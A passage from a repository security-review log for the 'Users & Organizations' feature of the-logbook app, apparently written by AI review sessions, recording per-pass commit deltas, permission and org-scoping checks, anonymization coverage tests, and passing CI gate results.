# Security Review 07 — Users & Organizations

**Prefix:** `USR` · **Iteration:** 07 · **Reviewed:** 2026-08-25 (pass 1), 2026-08-27 (pass 2), 2026-09-02 (pass 3), 2026-09-08 (pass 4), 2026-09-14 (pass 5), 2026-09-15 (pass 6), 2026-10-05 (pass 7), 2026-10-13 (pass 8, watchdog pickup), 2026-10-14 (pass 9, PR [#3250](https://github.com/thegspiro/the-logbook/pull/3250) — omitted from this line by that pass, corrected here), 2026-10-18 (pass 10), 2026-10-22 (pass 11), 2026-10-25 (pass 12, watchdog pickup), 2026-10-28 (pass 13, watchdog pickup), 2026-11-01 (pass 14, watchdog pickup), 2026-11-05 (pass 15, watchdog pickup), 2026-11-19 (pass 16, watchdog pickup), 2026-11-24 (pass 17, watchdog pickup), 2026-11-26 (pass 18, watchdog pickup), 2026-12-02 (pass 19, watchdog pickup), 2026-12-04 (pass 20), 2026-12-10 (pass 21, watchdog pickup), 2026-12-18 (pass 22, watchdog pickup) · **PR:** [#1814](https://github.com/thegspiro/the-logbook/pull/1814) (pass 1), [#1949](https://github.com/thegspiro/the-logbook/pull/1949) (pass 2), [#2402](https://github.com/thegspiro/the-logbook/pull/2402) (pass 4), [#2602](https://github.com/thegspiro/the-logbook/pull/2602) (pass 6), [#4871](https://github.com/thegspiro/the-logbook/pull/4871) (pass 19), [#4927](https://github.com/thegspiro/the-logbook/pull/4927) (pass 20), [#5105](https://github.com/thegspiro/the-logbook/pull/5105) (pass 21), pass 22 (this PR)

---

## Pass 22 (2026-12-18, watchdog pickup) — real delta: thirteen commits, every one already reviewed in full by other sessions (app-review B21, two suspension-policy review arcs, medical-screening/messaging/finance fixes that each touch one scope file) — 0 fixed by this pass, 0 new findings; one new route (the suspension-settings PATCH) read and found sound

**Step 0.** Fresh `gh api repos/thegspiro/the-logbook/pulls -X GET -f
state=open -f per_page=100`, filtered to `head.ref` starting with
`claude/security-review-`, returned zero results. `gh api
repos/thegspiro/the-logbook/pulls/5442` confirms Feature 06's pass-22 PR
(`claude/security-review-elections-ballots-p22`) is `merged: true`. A fresh
`git fetch origin main` plus `git reset --hard origin/main` put this
worktree at `3fe3f5c028` (PR #5442's merge commit), and row 06 in
`PROGRESS.md`'s rotation table is already plain `✅` there (not
`pending-merge`) — the prior iteration's own Step-0 bookkeeping already
rode along in that PR, so there is nothing left to carry forward here, and
this pass starts from a clean working tree. Row 07 (Users & organizations)
is confirmed the next `⬜` row.

**Baseline.** Pass 21's merge is `ac536d31b8` (PR #5105). **Head:**
`3fe3f5c028` (`origin/main`'s tip at the start of this iteration). 1982
commits between them, 1321 of which were already between pass 21's baseline
and head at the time pass 21 ran (pass 21 reviewed up to `ac536d31b8`
itself) — the real new window is everything from `ac536d31b8` to
`3fe3f5c028`.

**Scope:** unchanged from pass 21's fifteen files — `endpoints/users.py`,
`endpoints/organizations.py`, `endpoints/member_status.py`,
`endpoints/member_leaves.py`, `endpoints/leave_requests.py`,
`services/user_service.py`, `services/organization_service.py`,
`services/member_leave_service.py`, `services/leave_request_service.py`,
`services/member_anonymization_service.py`,
`services/membership_tier_service.py`, `services/leave_calendar_service.py`,
`models/user.py`, `schemas/user.py`, `schemas/organization.py`,
`app/mcp/tools/members.py`, `app/mcp/tools/organization.py`.

**Real delta.** `git diff --stat ac536d31b8..HEAD` across the scope files:
eight touched (256 insertions, 49 deletions) — `member_status.py` (+46/−12),
`organizations.py` (+128/−13), `users.py` (+18/−6), `models/user.py`
(+1/−14), `schemas/organization.py` (+35/−0),
`leave_request_service.py` (+33/−9), `member_anonymization_service.py`
(+8/−0), `organization_service.py` (+22/−2). The other seven are
byte-identical to pass 21's own read (confirmed by an empty
`git diff --stat` on each). Thirteen non-merge commits carry the whole
delta, every one already merged by other sessions and already reviewed
elsewhere before this iteration started:

- **`6176f48eba`** — app-review B21 pass 9. Its only touch in this
  feature's scope is `create_member`'s two welcome-email log lines, which
  it rewrote to name the member by id rather than username/email (Pitfall
  #33) — confirmed by reading the diff directly: `users.py:757/839`
  now reads `logger.info("Welcome email requested for new member {}",
new_user_id)` and `logger.error("Failed to send welcome email to member
{}: {}", new_user_id, e)`. No PII in a log argument, one formatting pass
  each — compliant with CLAUDE.md Pitfall #33.
- **`207362709c`** — dead-code removal (`#5167`). Deletes the unused
  `PositionKind` enum from `models/user.py`; `Position.kind` is unaffected
  (still a plain `String(20)`, documented against `POSITION_KINDS` in
  `core/permissions` instead). No behavior change.
- **`8832124452`** — wording fix on the no-platform-selected message in
  `check_email_settings` (`organizations.py`). Cosmetic.
- **`9e3de2742f`** — `get_setup_checklist`'s member/signed-in/MFA counts now
  filter `User.status.in_(ACTIVE_ACCOUNT_STATUSES)` and
  `User.deleted_at.is_(None)` instead of a bare `organization_id` match —
  read directly: this is the Pitfall #32 pattern done correctly (no literal
  `== UserStatus.ACTIVE`), bringing the checklist's counts in line with
  Platform Analytics.
- **`b69824f446`** — the integrations checklist item now counts
  `Integration` rows `where(Integration.organization_id == org_id)` and
  tests `_effective_status`/`_effective_enabled` — read directly, org-scoped,
  no new by-id query.
- **`a470088681`** — adds `medical_screening` to
  `update_organization_settings`'s excluded-keys set (alongside the
  pre-existing `membership_tiers`/email-domain exclusions), closing a gap
  where a `settings.manage` holder could write that section through the
  general settings PATCH and bypass `medical_screening.manage`'s own
  dedicated endpoint — read directly in `organization_service.py:565`,
  correctly shaped (an additive `and k != "..."` clause, same pattern as
  the pre-existing exclusions).
- **`06df356bf5`** — Message History coverage (Feature 25's own scope).
  Its only touch here is `_send_property_return_email` in
  `member_status.py`, which now records the delivery result via
  `email_svc.record_history(...)` in a session opened after the generator
  commits — read directly: no PII beyond the subject/recipient list already
  sent, no change to the member-status logic itself.
- **`0b36798855`** — one-line comment/docstring touch on
  `users.py` carried in from the medical-screening review fix commit;
  no code change in this feature's files beyond what `a470088681` already
  covers (same PR).
- **`cb91497565`** — `_pool()` in `leave_request_service.py` now also
  computes `duty_managers` (named-grant holders, falling back to wildcard
  holders only when nobody else holds the grant) via the shared
  `duty_holders()` helper, and `deciders_for`'s chief-notice fallback uses
  it instead of the raw `managers` set — read directly: `members` is still
  filtered `User.organization_id == org_id, User.is_active` before either
  set is built, so this is an audience-selection change with no new
  by-id query and no scoping change.
- **`ed6970915f`** — adds a `remove_member_evidence` call to
  `MemberAnonymizationService.anonymize_member`, erasing
  `KnowledgeTestEvidence` rows (and queuing their files for deletion) on
  anonymization — read in full (the new file,
  `services/knowledge_test_evidence.py`, 56 lines): every query and the
  delete both filter `KnowledgeTestEvidence.organization_id == org_id`
  _and_ `.user_id == str(user.id)`, so the erasure cannot reach another
  member's or another org's evidence row. This is exactly the
  "anonymization completeness" question this pass was asked to pay
  attention to — see the dedicated subsection below.
- **`58de5b3847`** — "Let a department choose what a suspension blocks"
  (#5328, 23 fix commits folded into one merge, each closing a review
  finding from its own PR's Devin/Codex/human review before landing on
  `main`). Touches this feature's scope at four points: a new
  `SuspensionSettings` schema, a new `PATCH
/organizations/settings/suspension` route, a
  `release_seats_the_suspension_policy_forbids` call added to the general
  settings PATCH and to the dedicated route, and `_enforce_account_reset_ceiling`
  in `users.py` reading `retained_user_permissions(target_user)` instead of
  `_collect_user_permissions(target_user)` so a suspended-but-still-senior
  officer's credentials stay out of a weaker manager's reach. Read in full
  — see the dedicated subsection below.
- **`faea0fb39c`** — adds a `reimbursement_request` field to
  `DualApprovalThresholdsUpdate` (Finance's own scope; touches
  `schemas/organization.py` only because that's where the shared dual-
  approval schema lives). No change to anything this feature owns.
- **`4f3c091777`** — adds `hours_board` to
  `update_organization_settings`'s excluded-keys set, the same shape as
  `a470088681`'s `medical_screening` exclusion (the Hours Board module has
  its own endpoint that validates its lists' ranks/positions before
  storing them) — read directly, correctly shaped.

### The new route, read against the full checklist: `PATCH /organizations/settings/suspension`

`organizations.py:1001-1059`. `require_permission("settings.manage",
"organization.update_settings", "members.manage")` — an OR-gate of three
permissions, none of which is in `DEFAULT_POSITIONS["member"]` or the
`firefighter` rank (confirmed: `grep -rn "settings.manage\|organization.update_settings\|members.manage" app/core/permissions.py` shows none seeded to the baseline member set), so this is not the Pitfall #23 broadly-seeded-grant pattern. Writes
`suspension_settings.model_dump(exclude_unset=False)` — the whole section,
every time, matching the docstring's "omitted switch is turned off rather
than left as it was" — so a partial client payload cannot silently leave a
stale switch on. `current_user.organization_id` is the only organization id
used anywhere in the handler or in `release_seats_the_suspension_policy_forbids`'s
call (no client-supplied org id reaches either), so §3 (XC-3) has nothing
to scope — there is no by-id read on this route at all, only a write to the
caller's own organization's settings row. `log_audit_event` is called after
the write with the three switch values in `event_data`, none of which is
PII (§5). No new model/migration: `suspension` is a key inside the existing
`Organization.settings` JSON column, consistent with every other settings
section (§7 n/a — no new table or column).

**One nested-JSON-mutation question worth settling explicitly (§7,
Pitfall #12):** `update_organization_settings` (`organization_service.py:511-710`
— the service method both the dedicated route and the general settings
PATCH route call) is the pre-existing, already-reviewed write path every
settings section goes through, and the `suspension` key is written by it
with no special case. It starts with `current_settings =
copy.deepcopy(org.settings or {})` (line 584), merges the incoming update
in with `_deep_merge_settings` (line 613, a real deep merge, not a shallow
`{**a, **b}` — the merge exists specifically so a partial PATCH of one
section doesn't wipe the rest of it, per the ORU-9 comment beside it), and
only then does `org.settings = updated_settings` (line 710) — the exact
deep-copy-then-reassign shape Pitfall #12 asks for, confirmed by reading
the method in full rather than trusting the pattern because other sections
use it correctly. Confirmed
behaviorally too:
`TestTurningShiftsOff::test_releases_a_suspended_members_future_seats`
(`tests/test_member_shift_release.py:314-339`) calls
`update_suspension_settings` directly, then asserts the write actually took
effect — the suspended member's future seats are released and their
standing claim ends — which could only happen if the saved value is what
`load_suspension_policy` reads back afterward, not a value that silently
failed to persist (ran clean, see gate below).

### Anonymization completeness — re-verified, not re-derived

The task that opened this iteration specifically asked whether
`member_anonymization_service.py` still scrubs what it claims to. Rather
than re-reading all 925 lines from scratch (which pass after pass has
already done, most recently and exhaustively at pass 13 when PII encryption
landed), this pass leaned on the mechanized guard that exists for exactly
this question:

- **`tests/test_anonymization_pii_coverage.py`** diffs every mapped
  attribute on `User` against what the service assigns and a reviewed
  `_DELIBERATELY_KEPT` allowlist (with a reason recorded for each kept
  group), and separately asserts the documented credential/MFA/OAuth fields
  are actually in the assigned set. Ran clean against the current `User`
  model (post this window's `PositionKind` removal and the suspension
  settings addition, neither of which touches a `User` column) — **3/3
  passed**, so no `User` column has drifted out of either the scrubbed set
  or the reviewed-kept list.
- **This window's one addition to the service** (`ed6970915f`'s
  `remove_member_evidence` call) is not a `User` column at all — it is a
  separate table (`KnowledgeTestEvidence`) the service now also clears.
  Read in full above: both the lookup and the delete are scoped to the
  member's own id _and_ their own organization, files are queued for
  deletion through the same `pending_file_deletions` mechanism the
  pre-existing waiver-attachment erasure uses on a delete failure, and the
  count is added to the same `counts` dict the endpoint returns, matching
  the service's own documented pattern (compare
  `remove_member_attachments`, called two lines above it).
- **`tests/test_member_anonymization.py` and
  `tests/test_member_anonymization_unit.py`** (41 tests total across all
  three anonymization test files) ran clean — see gate below.

No gap found. The completeness mechanism (the ratchet test, not a one-time
manual diff) is itself the finding worth recording as still working: a new
PII-bearing column or table added to `User` without updating the service
fails this test immediately, rather than waiting for a future review pass
to notice by eye.

### Re-enumeration (AST, not inherited from pass 21's count)

`users.py` 36 / `organizations.py` 31 (**up from 30** — the new
`update_suspension_settings` route) / `member_status.py` 17 /
`member_leaves.py` 7 / `leave_requests.py` 20 — **111 routes total**, up
from 110. Every route decorator's function carries a `Depends(` reference,
confirmed by a fresh AST walk over all five files (not trusted from pass
21's note). `scripts/check_route_permissions.py --strict`: **366** routes
checked app-wide against `APPLICATION_PAGES.md`, 0 errors, 0 warnings — the
new backend route needed no new entry because it has no dedicated frontend
route of its own (it is a settings-screen save action, matching how the
other `PATCH /settings/*` sub-routes are already registered).

**Permissionless-route baseline, re-counted directly:** **43** entries
across these five files in `tests/permissionless_route_baseline.txt`
(member_leaves 2, organizations 7, users **17**, member_status 1,
leave_requests 16). Pass 21 recorded "42" / "users 16" — one short; a fresh
`grep -c` against the current file finds 17 `users.py` entries, and the
file's own `git log -p` shows no `users.py` line added or removed in this
window, so pass 21's count itself undercounted rather than something
changing. Corrected here; not a security finding (the test file is the
actual guard, and it was already complete — only the prose note was off by
one). Spot-re-read two of the less-obvious entries directly rather than
trusting the "self-scoped by construction" label from memory:
`get_user_with_roles` and `get_user_consents` both take a `user_id` path
parameter but filter `User.organization_id == str(current_user.organization_id)`
before returning anything, and both gate cross-member access behind an
explicit permission check in the handler body (`users.view`/`members.view`/
`members.manage` for the former, `users.edit`/`members.manage` for the
latter) when the caller is not asking about themselves — correctly shaped,
not a bare sign-in gate.

**Standing items re-confirmed unchanged by reading, not by inheriting the
note:**

- **USR-5** (LOW/MED, unbounded lists; accepted) — `get_archived_members`
  (`member_status.py:1194`) still a bare `.scalars().all()`, gated on
  `members.manage`, no row cap. Unchanged.
- **USR-8** (MED, `GET /users` full-record exposure; accepted) —
  `list_users` (`users.py:188-196`) still gated
  `require_permission("users.view", "members.view", "members.manage")`, no
  row cap. Unchanged.
- **Pitfall #32 (account-status gating)** — `grep -rn "== UserStatus.ACTIVE"`
  across every scope file: 0 hits (this window's `9e3de2742f` commit, above,
  is a correct _fix_ of this exact pattern, not a new violation).
- **`validate_migrations.py --strict`** — the two-head fork pass 21 flagged
  (PR #5103) is resolved: a single head, `c4e19a7d3b58`, 920 revisions,
  confirmed by running the validator directly (see gate below). Nothing
  left for this pass to escalate.
- **ORU-1, USR-11, USR-12, USR-13, USR-14, USR-15** — unchanged, outside
  this window's diff.

**0 fixed by this review** (every commit in the real delta was already
correct when it landed, or already fixed by its own PR's review before
reaching `main`) **, 0 new findings.**

### Completion gate (pass 22)

| Check                                                                                                                              | Result                                                                                                             |
| ---------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------ |
| `flake8 app/ tests/ alembic/` (CI pin 7.4.1, confirmed via `flake8 --version`)                                                     | ✅ 0 violations                                                                                                    |
| `black --check app/ tests/ alembic/` (CI pin 26.10.1, confirmed via `black --version`)                                             | ✅ 4073 files unchanged                                                                                            |
| `isort --check-only app/ tests/ alembic/` (CI pin 9.0.2, confirmed via `isort --version`)                                          | ✅ clean                                                                                                           |
| `validate_migrations.py --strict`                                                                                                  | ✅ single head (`c4e19a7d3b58`), 920 revisions — pass 21's two-head fork is resolved                               |
| `generate_schema_docs.py --check`                                                                                                  | ✅ up to date                                                                                                      |
| `check_route_permissions.py --strict` (repo root)                                                                                  | ✅ 366 routes, 0 errors, 0 warnings                                                                                |
| `pytest tests/ -q -k "user or organization or member_status or member_leave or leave_request or anonymization or membership_tier"` | ✅ 1303 passed, 2 pre-existing environment-only skips (`py_vapid`, Docker Buildx Bake unavailable), 0 failed, 284s |
| `npm ci` (worktree's own `node_modules`)                                                                                           | ✅ 679 packages installed                                                                                          |
| `npm run typecheck`                                                                                                                | ✅ 0 errors                                                                                                        |
| `npm run lint`                                                                                                                     | ✅ 0 errors, 0 warnings (`--max-warnings 10`)                                                                      |

---

## Pass 21 (2026-12-10) — real delta: five small, already-reviewed commits (setup-checklist locking, a session-token-hashing comment, an RSVP-needs follow-up, notification-erasure push-row cleanup, a noqa removal) plus one newly-absorbed sibling file read whole — 0 fixed, 0 new findings; a pre-existing, out-of-scope migration fork flagged, not fixed

**Step 0.** Fresh `gh api repos/thegspiro/the-logbook/pulls -X GET -f
state=open -f per_page=100` found zero open PRs with `head.ref` starting
`claude/security-review-` (one open PR, #5103 "Merge the two migration heads
left on main", branch `claude/merge-migration-heads-1be182a0` — a different,
unrelated maintenance branch, so it does not block this iteration per Step
0's own definition). `git fetch origin main` confirmed this worktree already
at `main`'s tip (`ac536d31b`, PR #5099 — Feature 06 Elections & ballots pass
21 — merged). Row 07 (Users & organizations) was confirmed the first `⬜`
row in `PROGRESS.md`'s rotation table (00–06 all `✅`).

**Baseline.** Pass 20's merge commit is `a63f58603` (PR #4927). Confirmed an
ancestor of `HEAD` via `git merge-base --is-ancestor`. **Head:** `ac536d31b`
(origin/main's tip at the start of this iteration). 1321 commits between
baseline and head.

**Scope:** the fourteen files pass 20 (inheriting pass 19) settled on, plus
this pass's one addition (below): `endpoints/users.py`,
`endpoints/organizations.py`, `endpoints/member_status.py`,
`endpoints/member_leaves.py`, `endpoints/leave_requests.py`,
`services/user_service.py`, `services/organization_service.py`,
`services/member_leave_service.py`, `services/leave_request_service.py`,
`services/member_anonymization_service.py`, `services/membership_tier_service.py`,
`models/user.py`, `schemas/user.py`, `schemas/organization.py`,
`app/mcp/tools/members.py`, `app/mcp/tools/organization.py`.

**Real delta.** `git diff --stat a63f58603..HEAD` across the fourteen scope
files: only six touched (30 insertions, 7 deletions) —
`endpoints/organizations.py` (+7/−1), `endpoints/users.py` (+9/−2),
`models/user.py` (+1), `services/member_anonymization_service.py` (+10),
`services/member_leave_service.py` (+4/−2), `services/organization_service.py`
(+6/−2). The other eight scope files are byte-identical to pass 20's own
read — confirmed by an empty `git diff --stat`, not assumed. Five commits
carry the whole delta, all already merged to `main` by other sessions before
this iteration started, and all already reviewed by app-review's own pass 8
(2026-12-05) or by a cross-cutting pass:

- **`bd2163dfc`** — "fix(setup-checklist): acknowledging builds the list from
  a locked read (ORU2-39)". `get_organization_settings` gained a `for_update`
  parameter; `acknowledge_setup_checklist_item` now locks the org row before
  reading the acknowledged-items list it writes back.
- **`a51da698f`** — "Hash stored browser session tokens" (Feature 01's own
  change — `auth_service.py`, a new migration). The only touch inside this
  feature's scope is a one-line documenting comment on `Session.token` in
  `models/user.py` ("Indexed SHA-256 hex digests, never bearer credentials").
  No behavior in this feature's files changed; the comment matches the actual
  mechanism (confirmed by reading `auth_service.py`'s hashing calls and the
  migration's own name, `hash_session_tokens`). Full review of the hashing
  mechanism itself belongs to Feature 01 (Auth & session lifecycle), not
  re-derived here.
- **`ed94820bf`** — "fix(notifications): erasure, alert wording, bulk
  mark-read, push rows". Adds a `PushSubscription` delete to
  `MemberAnonymizationService.anonymize_member`, scoped
  `organization_id == str(user.organization_id), user_id == str(user.id)` —
  both columns read directly off the model (`models/notification.py:625`),
  both present on every row (`nullable=False`), so the delete cannot reach
  another member's or another org's device endpoint.
- **`387266065`** — "refactor(leave): drop two noqa E712 suppressions in the
  leave lookups (SCH2-48)". `member_leave_service.py`'s two
  `MemberLeaveOfAbsence.active == True  # noqa: E712` become
  `MemberLeaveOfAbsence.active.is_(True)` — same query, no `# noqa` left
  behind (CLAUDE.md's "no `# noqa` to silence a violation" preference);
  cosmetic, no logic change.
- **`600c24f1a`** — "Help hosts plan from event requests, and keep them
  current and bounded" (owner decision 2026-12-05; principally Events'
  scope). The only touch inside this feature's scope is `set_my_event_needs`
  (`users.py`) now also calling
  `EventService(db).apply_saved_needs_to_upcoming_rsvps(current_user)` after
  saving the two profile columns.

### Read in full against the checklist, not trusted from the commit messages

- **`acknowledge_setup_checklist_item` + `get_organization_settings`'s new
  `for_update` (§7, capacity-check locking pattern, Pitfall #27) — read
  directly.** `get_organization` (the function `get_organization_settings`
  delegates to) takes `for_update: bool = False`; when true it adds
  `.with_for_update().execution_options(populate_existing=True)` — the same
  lock-and-re-read-under-the-lock shape this feature's existing
  `update_organization_settings` and `generate_next_membership_id` already
  use (pass 1's own USR findings, re-confirmed present). The endpoint locks
  before reading the list it is about to write back, closing exactly the
  class of race `update_organization_settings`'s own locked read already
  guards against on the opposite direction (a concurrent settings save
  overwriting an acknowledgement, or vice versa) — both now take the same
  row lock inside one transaction, so MySQL serializes them rather than
  letting either's in-memory snapshot win. No new by-id query, no new
  client-supplied FK — not a §3/§14 concern.
- **`apply_saved_needs_to_upcoming_rsvps` (§3, §5) — read in full**
  (`event_service.py:3337-3387`, outside this feature's file list but called
  from a scope file's endpoint, so checked rather than assumed). Every
  `UPDATE` filters `EventRSVP.user_id == str(user.id)` **and**
  `EventRSVP.organization_id == str(user.organization_id)` — both the
  member's own rows and the caller's own org, so a member cannot touch
  another member's RSVP and a cross-org id collision cannot leak either
  direction. Restricted to RSVPs the member answered themselves
  (`RSVPHistory.changed_by.is_(None), is_automatic.is_(False)`) and to
  events not yet over, matching the function's own stated intent (a host's
  roster addition, or an RSVP to a past event, is never silently rewritten).
  The dietary column is further restricted to events with
  `ask_dietary_restrictions.is_(True)`, so a department that does not collect
  dietary data never receives it through this side door. No reason or health
  text crosses into an audit payload — the call sites and the function
  itself write only row counts.
- **The `PushSubscription` delete (§3, §5) — read in `models/notification.py`
  directly** (lines 625–660, confirmed above): both scoping columns exist and
  are `nullable=False`, so the delete's `WHERE` clause cannot silently widen
  to "any org" or "any user" through a NULL comparison. `p256dh`/`auth` keys
  are client device-encryption keys, not bearer credentials (unlike the
  session tokens `a51da698f` hashes), but they are still a device identity
  the department never needs once the member is erased — correct to remove,
  matching the function's own documented reasoning in the diff and
  `test_anonymization_pii_coverage.py`, which passed with this file
  unchanged (the row is additive to the counts dict, not a new table the
  test needs to learn about).

### A newly-absorbed sibling file, read whole: `services/leave_calendar_service.py`

Not previously named in this feature's scope-file list despite being the
service behind two `leave_requests.py` routes
(`GET /users/leave-requests/calendar`, `GET /users/leave-requests/export`),
both already counted in every prior pass's 110/108/… route total. Absorbed
into scope here, the way `member_anonymization_service.py` and
`membership_tier_service.py` were absorbed at pass 19. Zero diff since the
pass 20 baseline (confirmed via `git diff --stat`), so this is a first read,
not a re-verification — and it reads sound on every applicable dimension:

- **§1/§2** — both routes gate `require_permission("members.manage")`
  (`leave_requests.py:317`, `:344`), matching the module's own "managers"
  docstring comment.
- **§3** — every query in the service (`_users`, `_leaves`, `_requests`,
  `_covers`) filters `organization_id == org_id`, where `org_id` is always
  `_org(current_user)` from the endpoint — no client-supplied org, no by-id
  read that skips the filter.
- **§4** — the CSV export (`export_csv`) writes through `SafeCsvWriter`
  (`csv_export.py`'s helper, imported directly — confirmed by reading the
  import line and the `writer = SafeCsvWriter(buffer)` call), the exact
  mechanism Pitfall #15/Checklist §4 require; member names are free text and
  are the only values interpolated into rows.
- **§5** — neither the calendar response nor the export row ever includes a
  leave's reason (the file's own module docstring states this as a design
  invariant, and reading every field written into `LeaveCalendarEntry` and
  the CSV row list confirms no `reason`/`notes` column is read from
  `MemberLeaveOfAbsence` or `LeaveRequest` anywhere in the file); both routes
  call `log_audit_event` after the read, consistent with "reading it is
  audited, as it lists who is away".
- **§6** — the export is bounded (`MAX_EXPORT_DAYS = 366 * 5`, checked before
  any query runs, raising `ValueError` → 400 through `safe_error_detail`),
  and the calendar is bounded to one month by construction
  (`month_bounds`). Neither issues a per-row query (both batch-fetch users
  once via `_users` for the whole result set).
- **§7** — no model/migration surface of its own; reads three existing
  tables.

**0 findings.**

### Re-enumeration (AST, not inherited from pass 20's count)

`users.py` 36 / `organizations.py` 30 / `member_status.py` 17 /
`member_leaves.py` 7 / `leave_requests.py` 20 — **110 routes total**,
unchanged from pass 20 (no route added or removed this window). Every route
decorator's function body contains a `Depends(` reference, confirmed by a
fresh AST walk (not trusted from the prior pass's note).
`scripts/check_route_permissions.py --strict`: **355** routes checked
app-wide against `APPLICATION_PAGES.md` (up from 348 at pass 20 — growth
across the whole application in the 1321-commit window, not this feature
specifically), 0 errors, 0 warnings.

**Permissionless-route baseline, re-counted directly:** 42 entries across
these five files in `tests/permissionless_route_baseline.txt` (member_leaves
2, organizations 7, users 16 — the 14 pass 20 counted plus
`get_my_event_needs`/`set_my_event_needs`, which pass 20 itself added and
registered — member_status 1, leave_requests 16), each one self-scoped by
construction (`get_current_user`/`current_user` with no id parameter to point
elsewhere) or, for the leave-request group, scoped to the caller's own
leave/vote/question rows — re-read, not re-derived from pass 20's "41".

**Standing items re-confirmed unchanged by reading, not by inheriting the
note:**

- **USR-5** (LOW/MED, unbounded lists; accepted) — `get_archived_members`
  (`member_status.py:1160`) still a bare `.scalars().all()`, gated on
  `members.manage`, no row cap. Unchanged.
- **USR-8** (MED, `GET /users` full-record exposure; accepted) —
  `list_users` (`users.py:185-189`) still gated
  `require_permission("users.view", "members.view", "members.manage")`, no
  row cap. Unchanged.
- **Pitfall #32 (account-status gating)** — `grep -rn "== UserStatus.ACTIVE"`
  across every scope file: 0 hits. None of these files appear in
  `test_account_status_gates.py`'s `ALLOWED` exception list either, so there
  is no literal-comparison exception being carried for this feature.
- **Pitfall #14c (client-supplied FK validation)** —
  `leave_request_service.set_cover` (unchanged, zero diff this window) still
  resolves the client-supplied `approver_id` through a locked, org-scoped
  read (`User.id == approver_id, User.organization_id == org_id`) before
  trusting it, and validates `stand_in_id` against `pool.managers`, itself
  derived from the org-scoped settings read above it — re-read directly to
  confirm the shape pass 17's own review recorded still holds; not changed
  this window.
- **ORU-1 (create_member role-grant ceiling)** — `_enforce_role_grant_ceiling`
  call confirmed still present at `users.py:552`, inside `create_member`.
- **`member_anonymization_service.py`'s PII coverage** —
  `test_anonymization_pii_coverage.py` (4 tests) passed directly against the
  updated file, confirming the new `PushSubscription` delete did not
  disturb the guard's existing assertions about the other scrubbed columns.
- **USR-11, USR-12, USR-14, USR-15** — unchanged, still closed/fixed as pass
  20 left them; outside this window's diff.

**0 fixed by this review (nothing in the real delta needed a fix — all five
commits were already careful: correctly locked, correctly org/user-scoped,
correctly bounded, or a documenting comment with no behavior change), 0 new
findings.**

### A pre-existing, out-of-scope infrastructure issue — flagged, not fixed

`python3 scripts/validate_migrations.py --strict` fails: the Alembic chain
has **forked into two heads**, `45cdfe858df7`
(`20261209_1900_..._campaign_public_slug.py`) and `585c20727398`
(`20261209_1200_..._encrypt_youth_firesetter_child_age.py`) — 876 revisions
total. Neither migration, nor either PR that added them, touches any file in
this feature's scope (one is Grants & fundraising's campaign-slug work, the
other is Youth firesetter encryption) — this is a cross-cutting repository
defect, not a Users & Organizations code defect, and per CLAUDE.md Pitfall
#24's own spirit (a shared resource gets one dedicated fix, not a race of
independent ones) it is not fixed in this PR. It is **already being fixed**:
PR [#5103](https://github.com/thegspiro/the-logbook/pull/5103) ("Merge the
two migration heads left on main", branch
`claude/merge-migration-heads-1be182a0`) was open and mergeable
(`"mergeable": true`) at the time of this review, adding exactly the merge
revision this situation needs. Attempting a second, independent merge
revision from this branch would create a third head once both land, so the
right action here is to record the state and let #5103 resolve it — this
finding is a **completion-gate failure this pass could not close**, recorded
rather than silently worked around, per CLAUDE.md's "escalate, don't skip"
rule. `generate_schema_docs.py --check` is unaffected (it reads the models,
not the migration chain) and passed clean.

### Completion gate (pass 21)

| Check                                                                                                                                                                                      | Result                                                                                                                                              |
| ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ | --------------------------------------------------------------------------------------------------------------------------------------------------- |
| `flake8 app/ tests/ alembic/` (CI pin 7.4.1, via its own `PATH` entry — confirmed `flake8 --version` already resolved 7.4.1 ahead of a stray `uv`-managed install)                         | ✅ 0 violations                                                                                                                                     |
| `black --check app/ tests/ alembic/` (CI pin 26.10.1 — the plain `black` on `PATH` resolved a stray `uv`-managed 26.5.1, so run via `/usr/local/bin/black` directly, confirmed at 26.10.1) | ✅ 3792 files unchanged                                                                                                                             |
| `isort --check-only app/ tests/ alembic/` (CI pin 9.0.2, confirmed on `PATH`)                                                                                                              | ✅ clean                                                                                                                                            |
| `validate_migrations.py --strict`                                                                                                                                                          | ❌ **forked chain, 2 heads, 876 revisions — pre-existing, out of this feature's scope, already fixed by open PR #5103 (see above); not fixed here** |
| `generate_schema_docs.py --check`                                                                                                                                                          | ✅ up to date                                                                                                                                       |
| `check_route_permissions.py --strict` (repo root)                                                                                                                                          | ✅ 355 routes, 0 errors, 0 warnings                                                                                                                 |
| `pytest tests/ -q -k "user or organization or member_status or member_leave or leave_request or anonymization or membership_tier"`                                                         | ✅ 1262 passed, 2 pre-existing environment-only skips (`py_vapid`, Docker Buildx Bake unavailable), 0 failed, 238s                                  |
| `npm ci` (worktree's own `node_modules`, not inherited from the main checkout)                                                                                                             | ✅ 655 packages installed                                                                                                                           |
| `npm run typecheck`                                                                                                                                                                        | ✅ 0 errors                                                                                                                                         |
| `npm run lint`                                                                                                                                                                             | ✅ 0 errors, 0 warnings (`--max-warnings 10`)                                                                                                       |

---

## Pass 20 (2026-12-04) — real delta: two feature commits (saved RSVP needs on the user profile; notification erasure wired into both departure paths) reviewed against all seven dimensions — 0 fixed, 0 new findings

**Step 0.** Fresh `gh api repos/thegspiro/the-logbook/pulls?state=open` found
zero `claude/security-review-*` branches (only #4924, an unrelated link-shortener
feature). `git fetch origin main && git pull --ff-only` confirmed this worktree
already at `main`'s tip (`6427c9a4c`, PR #4926 — Feature 06 pass 20 — merged).
Row 07 was the next `⬜` row.

**Baseline.** Pass 19's merge commit is `7bcc124bb` (PR #4871). Confirmed an
ancestor of `HEAD` via `git merge-base --is-ancestor`.

**Scope:** the fourteen files pass 19 settled on: `endpoints/users.py`,
`endpoints/organizations.py`, `endpoints/member_status.py`,
`endpoints/member_leaves.py`, `endpoints/leave_requests.py`,
`services/user_service.py`, `services/organization_service.py`,
`services/member_leave_service.py`, `services/leave_request_service.py`,
`services/member_anonymization_service.py`, `services/membership_tier_service.py`,
`models/user.py`, `schemas/user.py`, `schemas/organization.py`,
`app/mcp/tools/members.py`, `app/mcp/tools/organization.py`.

**Real delta.** `git diff --stat 7bcc124bb..HEAD` across those fourteen files:
only `endpoints/users.py`, `models/user.py`, `schemas/user.py` and
`services/member_anonymization_service.py` touched (98 insertions, 2
deletions); the other ten byte-identical. Two commits carry the whole delta,
both already merged to `main` by other sessions before this iteration started:

- **`6371fa68f`** — "Remove an erased member's name from the department's
  notifications" (owner decision 2026-12-02). New
  `app/services/notification_erasure.py`, called from both `delete_user` and
